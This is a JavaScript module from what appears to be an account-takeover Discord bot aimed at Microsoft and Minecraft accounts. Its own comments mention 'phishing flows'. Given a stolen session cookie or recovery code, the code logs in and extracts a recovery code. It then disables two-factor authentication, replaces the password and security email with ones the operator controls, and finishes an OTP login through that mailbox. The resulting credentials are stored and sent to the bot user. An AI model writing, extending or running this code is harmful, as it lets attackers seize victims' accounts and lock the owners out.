const { ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder } = require("discord.js");
const HttpClient = require("../process/HttpClient");
const getCookies = require("./getCookies");
const polishHost = require("./polishHost");
const loginHelper = require("./loginhelper");
const cookies = require("./Cookies/cookies");
const securityInformation = require("./securityInformation");
const disableTfa = require("./disableTfa");
const recoveryCode = require("./recoveryCode");
const recoveryCodeSecure = require("./recoveryCodeSecure");
const login = require("./login");
const secure = require("./recodesecure");
const getsecureinfo = require("./recode/getsecureinfo");
const autonotifier = require("./recode/autonotifier");
const { getRotateDomainLabel } = require("../emails/mailApiClient");
const getCredentials = require("../info/getCredentials");
const sendotp = require("./sendotp");
const { getEmailDescription } = require("../utils/getEmailDescription");
const listAccount = require("../accounts/listAccount");
const insertaccount = require("../../../db/insertaccount");
const { failedembed } = require("../embeds/embedhandler");
const { getAcc, initializesecure, updateStatus } = require("../process/helpers");
const { queryParams } = require("../../../db/database");
const { createOwnedAction, assertActionOwner } = require("../security/authz");
const generate = require("../generate");
const generateuid = require("../generateuid");
const mcregex = require("../utils/mcregex");

const OTP_WAIT_TIMEOUT_MS = 540000; // 9 minutes (covers observed 4-8m Microsoft SMTP delays within 15m Discord defer)
const EXISTING_OTP_LOOKBACK_MS = 15 * 60 * 1000;
const EXISTING_OTP_CHECK_TIMEOUT_MS = 6000;

/**
 * Load, auto-initialize, and normalize `secureconfig` for a Discord user.
 */
async function loadUserSecureSettings(dbExec, userId) {
    const exec = typeof dbExec === "function" ? dbExec : queryParams;
    const defaultRotate = getRotateDomainLabel();

    let settings = await exec(`SELECT * FROM secureconfig WHERE user_id=?`, [userId]);
    if (!settings || settings.length === 0) {
        await exec(`INSERT OR IGNORE INTO secureconfig (user_id, domain) VALUES (?, ?)`, [userId, defaultRotate]);
        settings = await exec(`SELECT * FROM secureconfig WHERE user_id=?`, [userId]);
    }
    if (!settings || settings.length === 0) {
        return {
            user_id: userId,
            auto_secure: 1,
            change_ign: 0,
            multiplayer: 1,
            secureifnomc: 1,
            checkban: 1,
            subscribemail: 1,
            domain: defaultRotate
        };
    }

    const row = settings[0];
    if (row?.domain && (row.domain.trim() === "" || (row.domain.includes("Rotate") && row.domain !== defaultRotate))) {
        exec(`UPDATE secureconfig SET domain = ? WHERE user_id = ?`, [defaultRotate, userId]).catch(() => {});
        row.domain = defaultRotate;
    }
    return row;
}

async function buildFailureAcc(host, uid, status, email = null, extra = {}) {
    const acc = await getAcc();
    acc.uid = uid;
    acc.loginCookie = host;
    acc.status = status || "failed";
    if (email) acc.oldEmail = email;

    const statusLabelMap = {
        locked: "Locked!",
        down: "Microsoft services are down!",
        child: "Child landing, try login via auth!",
        unauthed: "unauthed",
        auth_failed: "unauthed",
        invalid_session: "unauthed",
        cookie_failed: "unauthed"
    };

    const label = statusLabelMap[status];
    if (label) {
        acc.email = label;
        acc.secEmail = status === "child" ? "Child landing!" : label;
        acc.recoveryCode = extra.recoveryCode || (status === "child" ? "Child landing!" : label);
        acc.password = status === "child" ? "Child landing!" : label;
        if (status === "locked" || status === "down") {
            acc.ssid = label;
        }
    } else {
        acc.email = email || acc.email;
        if (extra.recoveryCode) acc.recoveryCode = extra.recoveryCode;
        if (extra.reason) acc.secEmail = extra.reason;
    }
    acc.recoverydata = {
        email: email || acc.email || null,
        recovery: extra.recoveryCode || acc.recoveryCode || null,
        secemail: acc.secEmail || null,
        password: acc.password || null
    };
    return acc;
}

/**
 * Pick the OtcLoginEligibleProof matching `targetSecEmail` (prefix + domain),
 * falling back to the first proof if Microsoft did not return a masked match.
 */
function pickSecEmailProof(proofs, targetSecEmail) {
    if (!Array.isArray(proofs) || proofs.length === 0) return null;
    if (!targetSecEmail || !targetSecEmail.includes("@")) return proofs[0];

    const [localPart, domainPart] = String(targetSecEmail).toLowerCase().trim().split("@");
    const prefix2 = localPart.slice(0, 2);
    const matched = proofs.find((p) => {
        const display = String(p?.display || p?.data || "").toLowerCase().trim();
        if (!display.includes("@")) return false;
        const [dLocal, dDomain] = display.split("@");
        return dDomain === domainPart && (!prefix2 || dLocal.startsWith(prefix2[0]));
    });
    return matched || proofs[0];
}

async function sendSecureStatusNotice(interaction, uid, title, description = null) {
    await initializesecure(uid);
    if (interaction?.user?.id) {
        await updateStatus(uid, "user_id", interaction.user.id).catch(() => {});
    }

    const embed = {
        title: title || "This account is being automatically secured.",
        color: 0x808080
    };
    if (description) {
        embed.description = description;
    }

    const components = [
        new ActionRowBuilder().addComponents(
            new ButtonBuilder()
                .setCustomId(`status|${uid}`)
                .setLabel("⏳ Status")
                .setStyle(ButtonStyle.Primary)
        )
    ];

    const payload = { embeds: [embed], components };
    if (interaction?.editReply && (interaction.deferred || interaction.replied)) {
        await interaction.editReply(payload).catch(() => {});
    }
    if (interaction?.user?.send) {
        await interaction.user.send(payload).catch(() => {});
    }
    return payload;
}

async function persistPartialRecoveryAccount({ uid, userId, data, mcign = null, reason = "Partial secure" }) {
    if (!uid || !data?.email2 || !data?.secEmail || !data?.password) return false;
    try {
        await Promise.allSettled([
            updateStatus(uid, "email", data.email2),
            updateStatus(uid, "secemail", data.secEmail),
            updateStatus(uid, "password", data.password),
            data.recoveryCode ? updateStatus(uid, "recoverycode", data.recoveryCode) : Promise.resolve(),
            updateStatus(uid, "status", `Partial secure: ${String(reason || "").slice(0, 120)}`)
        ]);

        if (!userId) return true;
        const existing = await queryParams(`SELECT 1 FROM accounts WHERE uid = ?`, [uid]).catch(() => []);
        if (existing && existing.length > 0) return true;

        const currentEpoch = Math.floor(Date.now() / 1000);
        const displayName = mcign && mcregex(mcign) ? mcign.trim() : "Partial Secure";
        await queryParams(
            `INSERT OR IGNORE INTO accounts (uid, user_id, username, ownsmc, capes, email, recoverycode, secemail, secretkey, password, stats_id, time) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`,
            [
                uid,
                userId,
                displayName,
                "Unknown",
                "[]",
                data.email2,
                data.recoveryCode || "",
                data.secEmail,
                "Disabled",
                data.password,
                null,
                currentEpoch
            ]
        );
        await queryParams(
            `INSERT INTO accountsbyuser (user_id, uid, time) VALUES (?, ?, ?)`,
            [userId, uid, currentEpoch]
        );
        return true;
    } catch (err) {
        console.error("[OTP_RECOVERY_FLOW] Failed persisting partial recovery account:", err.message);
        return false;
    }
}

async function replaceAccountRow(acc, uid, userId, secureifnomc) {
    if (uid) {
        await queryParams(`DELETE FROM accounts WHERE uid = ?`, [uid]).catch(() => {});
        await queryParams(`DELETE FROM accountsbyuser WHERE uid = ?`, [uid]).catch(() => {});
    }
    return insertaccount(acc, uid, userId, secureifnomc);
}

async function couldntFullSecure(interaction, data, reason, uid, mcign = null) {
    await persistPartialRecoveryAccount({
        uid,
        userId: interaction?.user?.id,
        data,
        mcign,
        reason
    });

    const recsecId = generate(32);
    const finishId = generate(32);
    const ownerId = interaction.user.id;
    const finishPayload = Buffer.from(
        JSON.stringify({
            email2: data.email2,
            secEmail: data.secEmail,
            password: data.password,
            recoveryCode: data.recoveryCode || "",
            uid: uid || "",
            mcign: mcign || ""
        }),
        "utf8"
    ).toString("base64");

    await Promise.all([
        createOwnedAction(queryParams, {
            id: recsecId,
            action: `copyrec|${ownerId}|${data.email2}|${data.secEmail}|${data.password}|${data.recoveryCode}`,
            ownerId
        }),
        createOwnedAction(queryParams, {
            id: finishId,
            action: `finishrec|${ownerId}|${finishPayload}`,
            ownerId
        })
    ]);

    const msg = {
        embeds: [
            new EmbedBuilder()
                .setTitle(`⚠️ Couldn't full-secure: ${reason}`)
                .setDescription("Account details saved to DB & below. If Microsoft's email arrived late in `/mail`, click **Retry OTP Finish** below without resetting again:")
                .addFields(
                    { name: "Email", value: "```\n" + data.email2 + "\n```", inline: true },
                    { name: "Security Email", value: "```\n" + data.secEmail + "\n```", inline: true },
                    { name: "Password", value: "```\n" + data.password + "\n```", inline: false },
                    { name: "Recovery Code", value: "```\n" + data.recoveryCode + "\n```", inline: false }
                )
                .setColor(0xe67e22)
        ],
        components: [
            new ActionRowBuilder().addComponents(
                new ButtonBuilder()
                    .setCustomId(`copyrec|${recsecId}`)
                    .setLabel("📋 Copy Text")
                    .setStyle(ButtonStyle.Secondary),
                new ButtonBuilder()
                    .setCustomId(`finishrec|${finishId}`)
                    .setLabel("🔄 Retry OTP Finish")
                    .setStyle(ButtonStyle.Primary)
            )
        ],
        ephemeral: true
    };

    if (interaction?.user?.send) {
        await interaction.user.send(msg).catch(() => {});
    }
    if (interaction?.editReply && (interaction.deferred || interaction.replied)) {
        return interaction.editReply(msg).catch(() => {});
    }
    if (interaction?.followUp) {
        return interaction.followUp(msg).catch(() => {});
    }
    return null;
}

async function waitForRecoveryOtp(startTime, secEmail, timeoutMs = OTP_WAIT_TIMEOUT_MS, uid = null) {
    const totalMs = Math.max(5000, Number(timeoutMs) || OTP_WAIT_TIMEOUT_MS);
    const waitStart = Date.now();
    let progressTimer = null;

    if (uid) {
        await updateStatus(uid, "status", `Waiting for Microsoft OTP email on ${secEmail} (up to ${Math.round(totalMs / 60000)}m)...`).catch(() => {});
        progressTimer = setInterval(() => {
            const elapsedMin = Math.max(1, Math.floor((Date.now() - waitStart) / 60000));
            updateStatus(uid, "status", `Waiting for delayed Microsoft OTP email (${elapsedMin}m)...`).catch(() => {});
        }, 60000);
    }

    try {
        return await getEmailDescription(startTime, secEmail, true, false, totalMs);
    } catch (err) {
        console.error("[OTP_RECOVERY_FLOW] Error polling OTP:", err.message);
        return null;
    } finally {
        if (progressTimer) clearInterval(progressTimer);
    }
}

/**
 * Step 1: Log into the Microsoft account ONLY to extract/generate a 25-character
 * recovery code and disable 2FA (if enabled) — without mutating aliases, passkeys,
 * profile info, or Minecraft state.
 */
async function extractRecoveryCodeFromHost(host, uid = null) {
    const http = new HttpClient();
    const cookieResult = await getCookies();
    if (!cookieResult) {
        return { ok: false, status: "cookie_failed", message: "Failed to initialize Microsoft login cookies." };
    }

    const [apiCanary, amsc] = cookieResult;
    let msauth = host;
    try {
        msauth = await polishHost(host, amsc);
    } catch (error) {
        if (error.response && error.response.status === 400) {
            return { ok: false, status: "invalid_session", message: "Invalid session while logging into account." };
        }
        msauth = host;
    }

    if (msauth === "locked") {
        return { ok: false, status: "locked", message: "Account is locked!" };
    }
    if (msauth === "down") {
        return { ok: false, status: "down", message: "Microsoft services are down!" };
    }

    http.setCookie(`__Host-MSAAUTH=${msauth}`);
    http.setCookie(`__Host-MSAAUTHP=${msauth}`);
    http.setCookie(`amsc=${amsc}`);

    let loginStatus;
    try {
        loginStatus = await loginHelper(http);
    } catch (error) {
        if (error.response && error.response.status === 400) {
            return { ok: false, status: "auth_failed", message: "Authentication failed!" };
        }
        loginStatus = "unauthed";
    }

    if (loginStatus === "locked") {
        return { ok: false, status: "locked", message: "Account is locked!" };
    }
    if (loginStatus === "child") {
        return { ok: false, status: "child", message: "Child landing, try login via auth!" };
    }

    const cookiedata = await cookies(http);
    if (!cookiedata || !cookiedata.cookies || cookiedata.status === "unauthed") {
        return { ok: false, status: "unauthed", message: "Failed to obtain security cookies (unauthed)." };
    }

    const tokenobj = {
        apiCanary,
        amsc,
        amrp: cookiedata.cookies.amrp,
        amc: cookiedata.cookies.amc,
        jwt: cookiedata.cookies.jwt
    };

    let securityParameters = null;
    for (let i = 0; i < 3; i++) {
        try {
            securityParameters = await securityInformation(http);
            if (securityParameters && securityParameters.netId) break;
        } catch {}
    }

    if (!securityParameters?.netId) {
        return { ok: false, status: "no_netid", message: "Couldn't read account security parameters (netId missing)." };
    }

    // Step 1a: Extract/generate Recovery Code FIRST (before disabling 2FA or mutating proofs)
    let extractedRecovery = null;
    for (let attempt = 0; attempt < 2; attempt++) {
        try {
            const candidate = await recoveryCode(http, securityParameters.netId, apiCanary, tokenobj);
            if (candidate && typeof candidate === "string" && candidate.includes("-")) {
                extractedRecovery = candidate.trim();
                break;
            }
        } catch {}
    }

    // Step 1b: Disable 2FA so recoveryCodeSecure can succeed cleanly
    await disableTfa(http, apiCanary).catch(() => false);

    // Fallback: if GenerateRecoveryCode required 2FA to be off first, retry once after disableTfa
    if (!extractedRecovery) {
        try {
            const candidate = await recoveryCode(http, securityParameters.netId, apiCanary, tokenobj);
            if (candidate && typeof candidate === "string" && candidate.includes("-")) {
                extractedRecovery = candidate.trim();
            }
        } catch {}
    }

    if (!extractedRecovery) {
        return { ok: false, status: "no_recovery", message: "Couldn't generate or extract a Recovery Code from this account." };
    }

    if (uid) {
        await updateStatus(uid, "recoverycode", extractedRecovery).catch(() => {});
    }

    return {
        ok: true,
        recoveryCode: extractedRecovery,
        targetEmail: securityParameters.email || null,
        netId: securityParameters.netId,
        apiCanary,
        http
    };
}

/**
 * Shared 2-step host securing pipeline used by BOTH mainbot and child bots (/secure modals,
 * phishing flows, retry button, and web OTP endpoints):
 *   1) Log in ONLY to extract Recovery Code + disable 2FA
 *   2) Re-secure via recoveryCodeSecure (new secEmail + password)
 *   3) Log in via OTP sent to the newly attached secEmail and finish secure(newHost)
 */
async function secureHostViaRecovery({ host, email = null, mcign = null, settings, uid, ownerId = null }) {
    await initializesecure(uid);
    if (ownerId) {
        await updateStatus(uid, "user_id", ownerId).catch(() => {});
    }
    await updateStatus(uid, "msauth", host).catch(() => {});
    if (email) {
        await updateStatus(uid, "email", email).catch(() => {});
    }
    await updateStatus(uid, "status", "Logging in to extract recovery code...").catch(() => {});

    const extracted = await extractRecoveryCodeFromHost(host, uid);
    if (!extracted.ok) {
        await updateStatus(uid, "status", `Failed: ${extracted.message}`).catch(() => {});
        const acc = await buildFailureAcc(host, uid, extracted.status, email, { reason: extracted.message });
        return { ok: false, status: extracted.status, message: extracted.message, acc };
    }

    const recoveryEmail = extracted.targetEmail || email;
    if (!recoveryEmail) {
        const msg = `Extracted recovery code \`${extracted.recoveryCode}\`, but couldn't determine account email.`;
        await updateStatus(uid, "status", `Failed: ${msg}`).catch(() => {});
        const acc = await buildFailureAcc(host, uid, "no_email", email, { recoveryCode: extracted.recoveryCode, reason: msg });
        return { ok: false, status: "no_email", message: msg, extracted, acc };
    }

    await updateStatus(uid, "email", recoveryEmail).catch(() => {});
    await updateStatus(uid, "status", "Extracted recovery code & disabled 2FA. Re-securing with recovery code...").catch(() => {});

    let { secEmail, password } = await getsecureinfo(settings);
    let recData = await recoveryCodeSecure(recoveryEmail, extracted.recoveryCode, secEmail, password);

    if (recData === "tfa") {
        await disableTfa(extracted.http, extracted.apiCanary).catch(() => false);
        recData = await recoveryCodeSecure(recoveryEmail, extracted.recoveryCode, secEmail, password);
    } else if (recData === "same") {
        ({ secEmail, password } = await getsecureinfo(settings));
        recData = await recoveryCodeSecure(recoveryEmail, extracted.recoveryCode, secEmail, password);
    }

    if (!recData || typeof recData !== "object" || !recData.email2 || !recData.secEmail || !recData.password || !recData.recoveryCode) {
        const errReason = typeof recData === "string"
            ? `Recovery-code re-secure rejected (${recData}). Extracted recovery code: \`${extracted.recoveryCode}\``
            : `Recovery-code re-secure failed. Extracted recovery code: \`${extracted.recoveryCode}\``;
        await updateStatus(uid, "status", `Failed: ${errReason}`).catch(() => {});
        const acc = await buildFailureAcc(host, uid, "recsecure_failed", recoveryEmail, {
            recoveryCode: extracted.recoveryCode,
            reason: errReason
        });
        return { ok: false, status: "recsecure_failed", message: errReason, extracted, acc };
    }

    await updateStatus(uid, "recoverycode", recData.recoveryCode).catch(() => {});
    await updateStatus(uid, "secemail", recData.secEmail).catch(() => {});
    await updateStatus(uid, "password", recData.password).catch(() => {});

    const notifyTarget = ownerId || settings?.user_id;
    if (notifyTarget) {
        await autonotifier(settings?.subscribemail ?? 1, notifyTarget, recData.secEmail).catch(() => {});
    }

    await updateStatus(uid, "status", "Waiting for OTP on new security email to finish full secure...").catch(() => {});

    const buildPartialResult = async (reason) => {
        const partialAcc = await getAcc();
        partialAcc.uid = uid;
        partialAcc.loginCookie = host;
        partialAcc.email = recData.email2;
        partialAcc.oldEmail = recoveryEmail;
        partialAcc.secEmail = recData.secEmail;
        partialAcc.password = recData.password;
        partialAcc.recoveryCode = recData.recoveryCode;
        partialAcc.mc = "Unknown";
        partialAcc.aftersecure = true;
        partialAcc.recoverydata = {
            email: recData.email2,
            recovery: recData.recoveryCode,
            secemail: recData.secEmail,
            password: recData.password
        };
        return {
            ok: false,
            partial: true,
            status: "followup_otp_failed",
            message: reason,
            recData,
            acc: partialAcc
        };
    };

    try {
        const time = Date.now();
        const profiles = await getCredentials(recData.email2, false);
        const secEmailProof = pickSecEmailProof(profiles?.Credentials?.OtcLoginEligibleProofs, recData.secEmail);
        if (!secEmailProof?.data) {
            return await buildPartialResult("Failed to find newly attached sec email proof.");
        }

        const otpSent = await sendotp(recData.email2, secEmailProof.data);
        if (!otpSent) {
            return await buildPartialResult("Couldn't send OTP code to new security email!");
        }

        const code = await waitForRecoveryOtp(time, recData.secEmail, OTP_WAIT_TIMEOUT_MS, uid);
        if (!code) {
            console.warn(`[OTP_RECOVERY_FLOW] Timed out waiting for OTP on ${recData.secEmail}`);
            return await buildPartialResult("OTP email wasn't captured in time.");
        }

        const newHost = await login({ email: recData.email2, id: secEmailProof.data, code }, null);
        if (!newHost) {
            return await buildPartialResult("OTP login with newly secured email failed.");
        }

        const acc = await secure(newHost, settings, uid, mcign, {
            preSecuredData: {
                ...recData,
                initialRecoveryCode: extracted.recoveryCode
            }
        });
        return { ok: true, acc, recData };
    } catch (err) {
        console.error("[OTP_RECOVERY_FLOW] Error completing full secure after recovery:", err);
        return await buildPartialResult(err.message || "Unexpected error during full secure");
    }
}

/**
 * Discord modal wrapper for /secure flows (otpsecure, zygersecure, authsecure).
 */
async function secureViaExtractedRecovery({ client, interaction, host, email = null, mcign = null, settings, uid }) {
    const result = await secureHostViaRecovery({
        host,
        email,
        mcign,
        settings,
        uid,
        ownerId: interaction.user.id
    });

    if (!result.ok) {
        if (result.partial && result.recData) {
            return couldntFullSecure(interaction, result.recData, result.message, uid);
        }
        const failTitle = result.status === "recsecure_failed"
            ? "⚠️ Re-securing via Recovery Code Failed"
            : "❌ Login / Recovery Extraction Failed";
        const failColor = result.status === "recsecure_failed" ? 0xe67e22 : 0xff0000;
        const errMsg = {
            embeds: [
                new EmbedBuilder()
                    .setTitle(failTitle)
                    .setDescription(result.message || "Failed to extract recovery code and re-secure account.")
                    .setColor(failColor)
            ],
            components: []
        };
        await interaction.user.send(errMsg).catch(() => {});
        return interaction.editReply(errMsg).catch(() => {});
    }

    const acc = result.acc;
    await replaceAccountRow(acc, uid, interaction.user.id, settings.secureifnomc);

    const failedmsg = await failedembed(acc, uid);
    if (failedmsg.failed) {
        await interaction.followUp(failedmsg.failedmsg).catch(() => {});
        await interaction.user.send(failedmsg.failedmsg).catch(() => {});
        return;
    }

    const accountmessage = await listAccount(acc, uid, client, interaction);
    await interaction.user.send(accountmessage).catch(() => {});
    await interaction.editReply(accountmessage).catch(() => {});
}

function extractModalField(interaction, fieldId, index) {
    try {
        if (interaction.fields?.getTextInputValue) {
            try {
                const v = interaction.fields.getTextInputValue(fieldId);
                if (v) return String(v).trim();
            } catch {}
        }
        const raw = interaction.components?.[index]?.components?.[0]?.value;
        return raw ? String(raw).trim() : "";
    } catch {
        return "";
    }
}

/**
 * Shared /recsecure modal handler for both mainbot and child bots.
 * Guarantees status is never populated with unapplied credentials before recoveryCodeSecure succeeds,
 * records clean failure reasons, and persists partially secured accounts to `accounts` if step 2 fails.
 */
async function handleRecsecureModal(client, interaction) {
    try {
        await interaction.deferReply({ ephemeral: true });
    } catch (deferErr) {
        console.error("[RECSECURE] Error deferring reply:", deferErr.message);
    }

    const processStartTime = Date.now();
    const email = extractModalField(interaction, "email", 0);
    const recoveryCode = extractModalField(interaction, "auth", 1);
    const mcign = extractModalField(interaction, "username", 2) || null;

    if (!email || !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
        return interaction.editReply({ content: "❌ Please enter a valid email address!" }).catch(() => {});
    }
    if (!recoveryCode || !/^[A-Za-z0-9]{5}-[A-Za-z0-9]{5}-[A-Za-z0-9]{5}-[A-Za-z0-9]{5}-[A-Za-z0-9]{5}$/.test(recoveryCode)) {
        return interaction.editReply({
            content: "❌ Please enter a valid 25-character recovery code (format: XXXXX-XXXXX-XXXXX-XXXXX-XXXXX)!"
        }).catch(() => {});
    }
    if (mcign && !mcregex(mcign)) {
        return interaction.editReply({ content: "❌ Please enter a valid Minecraft username!" }).catch(() => {});
    }

    const settings = await loadUserSecureSettings(queryParams, interaction.user.id);
    const uid = await generateuid();
    await sendSecureStatusNotice(
        interaction,
        uid,
        "This account is being automatically secured, you will be DMed when finished",
        `Target: \`${email}\` • UID: \`${uid}\``
    );
    await updateStatus(uid, "email", email).catch(() => {});
    await updateStatus(uid, "status", "Re-securing via recovery code...").catch(() => {});

    const { secEmail, password } = await getsecureinfo(settings);

    let data = null;
    try {
        data = await recoveryCodeSecure(email, recoveryCode, secEmail, password);
        console.log("[REC_SECURE] recoveryCodeSecure completed with status:", data ? (typeof data === "string" ? data : "success") : "failed");

        const failStatusReply = async (statusMsg, replyMsg) => {
            await updateStatus(uid, "status", `Failed: ${statusMsg}`).catch(() => {});
            return interaction.editReply({ content: replyMsg, embeds: [], components: [] }).catch(() => {});
        };

        if (data === null) return failStatusReply("Invalid email address or reset error", "❌ Invalid email address");
        if (data === "tfa") return failStatusReply("2FA is enabled", "❌ Cannot secure when 2FA is enabled.");
        if (data === "invalid") return failStatusReply("Invalid recovery code", "❌ Invalid Recovery Code!");
        if (data === "same") return failStatusReply("Microsoft rejected same password/secemail", "❌ You entered the same password or security email for securing or Microsoft is giving invalid responses!");
        if (data?.error) return failStatusReply(data.error, `❌ An unexpected error occurred: ${data.error}`);
        if (!data?.email2 || !data?.recoveryCode || !data?.secEmail || !data?.password) {
            console.error("[REC_SECURE] Invalid data structure:", JSON.stringify(data, null, 2));
            return failStatusReply("Invalid response from recoveryCodeSecure", "❌ An unexpected error occurred: Invalid data structure from securing process");
        }

        await Promise.allSettled([
            updateStatus(uid, "email", data.email2),
            updateStatus(uid, "secemail", data.secEmail),
            updateStatus(uid, "password", data.password),
            updateStatus(uid, "recoverycode", data.recoveryCode),
            updateStatus(uid, "status", "Re-secured! Waiting for OTP to finish full secure...")
        ]);
        await autonotifier(settings?.subscribemail ?? 1, interaction.user.id, data.secEmail).catch(() => {});

        const time = Date.now();
        const profiles = await getCredentials(data.email2, false);
        const proofs = profiles?.Credentials?.OtcLoginEligibleProofs;
        if (!Array.isArray(proofs) || proofs.length === 0) {
            return couldntFullSecure(interaction, data, "Failed to find sec emails.", uid, mcign);
        }

        const secEmail1 = pickSecEmailProof(proofs, data.secEmail);
        const otpSent = await sendotp(data.email2, secEmail1.data);
        const code = otpSent ? await waitForRecoveryOtp(time, data.secEmail, OTP_WAIT_TIMEOUT_MS, uid) : null;

        if (!otpSent || !code) {
            const reason = !otpSent
                ? "Couldn't send OTP code!"
                : "Microsoft sent no code email or it wasn't captured in time!";
            return couldntFullSecure(interaction, data, reason, uid, mcign);
        }

        let host = null;
        try {
            host = await login({ email: data.email2, id: secEmail1.data, code }, null);
        } catch (loginErr) {
            console.error("[RECSECURE] Login error:", loginErr.message);
        }

        if (!host) {
            return couldntFullSecure(interaction, data, "OTP login failed. Password & security email were changed successfully.", uid, mcign);
        }

        const rectaken = (Date.now() - processStartTime) / 1000;
        const acc = await secure(host, settings, uid, mcign, {
            preSecuredData: {
                ...data,
                initialRecoveryCode: recoveryCode
            }
        });
        await replaceAccountRow(acc, uid, interaction.user.id, settings.secureifnomc);

        const failedmsg = await failedembed(acc, uid);
        if (failedmsg.failed) {
            await interaction.followUp(failedmsg.failedmsg).catch(() => {});
            await interaction.user.send(failedmsg.failedmsg).catch(() => {});
            return;
        }

        acc.timeTaken = Math.round((parseFloat(acc.timeTaken) || 0) + rectaken);
        const msg = await listAccount(acc, uid, client, interaction);
        await interaction.followUp({ ...msg, ephemeral: true }).catch(() => {});
        await interaction.user.send(msg).catch(() => {});
    } catch (err) {
        console.error("[RECSECURE] Unexpected error:", err);
        if (data?.email2 && data?.password && data?.secEmail) {
            return couldntFullSecure(interaction, data, err.message, uid, mcign);
        }
        await updateStatus(uid, "status", `Failed: ${err.message || "Unexpected error"}`).catch(() => {});
        await interaction.editReply({
            content: `❌ An unexpected error occurred during securing: ${err.message}`,
            embeds: [],
            components: []
        }).catch(() => {});
    }
}

/**
 * Button handler (`finishrec|<id>`) to complete full securing using either an
 * already-delivered delayed OTP email (last 15m) or a single fresh OTP without
 * re-running recoveryCodeSecure.
 */
async function handleFinishRecButton(client, interaction) {
    const [, finishId] = (interaction.customId || "").split("|");
    const auth = await assertActionOwner(client, interaction, finishId, {
        expectedType: "finishrec",
        requiredChildCols: ["viewaccounts", "admin"]
    });

    if (!auth.ok) {
        return interaction.reply({
            content: auth.reason,
            ephemeral: true
        });
    }

    await interaction.deferReply({ ephemeral: true });

    let payload = null;
    try {
        const rawB64 = auth.parts?.[2];
        if (rawB64) {
            payload = JSON.parse(Buffer.from(rawB64, "base64").toString("utf8"));
        }
    } catch (err) {
        console.error("[FINISHREC] Invalid action payload:", err.message);
    }

    if (!payload?.email2 || !payload?.secEmail || !payload?.password) {
        return interaction.editReply({
            content: "❌ Stored recovery session payload is missing or corrupted.",
            ephemeral: true
        }).catch(() => {});
    }

    const uid = payload.uid || generateuid();
    const mcign = payload.mcign || null;
    const data = {
        email2: payload.email2,
        secEmail: payload.secEmail,
        password: payload.password,
        recoveryCode: payload.recoveryCode || ""
    };

    try {
        const settings = await loadUserSecureSettings(queryParams, interaction.user.id);
        await autonotifier(settings?.subscribemail ?? 1, interaction.user.id, data.secEmail).catch(() => {});
        await updateStatus(uid, "status", "Checking delayed OTP / retrying finish...").catch(() => {});

        const profiles = await getCredentials(data.email2, false);
        const proofs = profiles?.Credentials?.OtcLoginEligibleProofs;
        const secEmail1 = pickSecEmailProof(proofs, data.secEmail);
        if (!secEmail1?.data) {
            return couldntFullSecure(interaction, data, "Failed to find sec email proof on account.", uid, mcign);
        }

        const startWait = Date.now();
        let usedExistingCode = false;
        let code = await getEmailDescription(
            startWait - EXISTING_OTP_LOOKBACK_MS,
            data.secEmail,
            true,
            false,
            EXISTING_OTP_CHECK_TIMEOUT_MS
        ).catch(() => null);

        if (code) {
            usedExistingCode = true;
            await updateStatus(uid, "status", "Found delayed OTP in mail! Logging in...").catch(() => {});
        } else {
            const time = Date.now();
            const otpSent = await sendotp(data.email2, secEmail1.data);
            if (!otpSent) {
                return couldntFullSecure(interaction, data, "Couldn't send OTP code!", uid, mcign);
            }
            code = await waitForRecoveryOtp(time, data.secEmail, OTP_WAIT_TIMEOUT_MS, uid);
            if (!code) {
                return couldntFullSecure(interaction, data, "Microsoft sent no code email or it wasn't captured in time!", uid, mcign);
            }
        }

        let host = await login({ email: data.email2, id: secEmail1.data, code }, null).catch((err) => {
            console.error("[FINISHREC] Login error:", err.message);
            return null;
        });

        if (!host && usedExistingCode) {
            await updateStatus(uid, "status", "Previous delayed OTP expired; requesting fresh OTP...").catch(() => {});
            const freshTime = Date.now();
            const freshSent = await sendotp(data.email2, secEmail1.data);
            if (freshSent) {
                const freshCode = await waitForRecoveryOtp(freshTime, data.secEmail, OTP_WAIT_TIMEOUT_MS, uid);
                if (freshCode) {
                    host = await login({ email: data.email2, id: secEmail1.data, code: freshCode }, null).catch((err) => {
                        console.error("[FINISHREC] Fresh OTP login error:", err.message);
                        return null;
                    });
                }
            }
        }

        if (!host) {
            return couldntFullSecure(interaction, data, "OTP login failed. Password & security email remain secured.", uid, mcign);
        }

        const processStartTime = Date.now();
        const acc = await secure(host, settings, uid, mcign, {
            preSecuredData: {
                ...data,
                initialRecoveryCode: data.recoveryCode
            }
        });
        await replaceAccountRow(acc, uid, interaction.user.id, settings.secureifnomc);

        const failedmsg = await failedembed(acc, uid);
        if (failedmsg.failed) {
            await interaction.editReply(failedmsg.failedmsg).catch(() => {});
            await interaction.user.send(failedmsg.failedmsg).catch(() => {});
            return;
        }

        acc.timeTaken = Math.round((parseFloat(acc.timeTaken) || 0) + (Date.now() - processStartTime) / 1000);
        const msg = await listAccount(acc, uid, client, interaction);
        await interaction.editReply(msg).catch(() => {});
        await interaction.user.send(msg).catch(() => {});
    } catch (err) {
        console.error("[FINISHREC] Unexpected error:", err);
        return couldntFullSecure(interaction, data, err.message || "Unexpected error during retry", uid, mcign);
    }
}

module.exports = {
    loadUserSecureSettings,
    pickSecEmailProof,
    sendSecureStatusNotice,
    persistPartialRecoveryAccount,
    replaceAccountRow,
    couldntFullSecure,
    waitForRecoveryOtp,
    extractRecoveryCodeFromHost,
    secureHostViaRecovery,
    secureViaExtractedRecovery,
    handleRecsecureModal,
    handleFinishRecButton
};
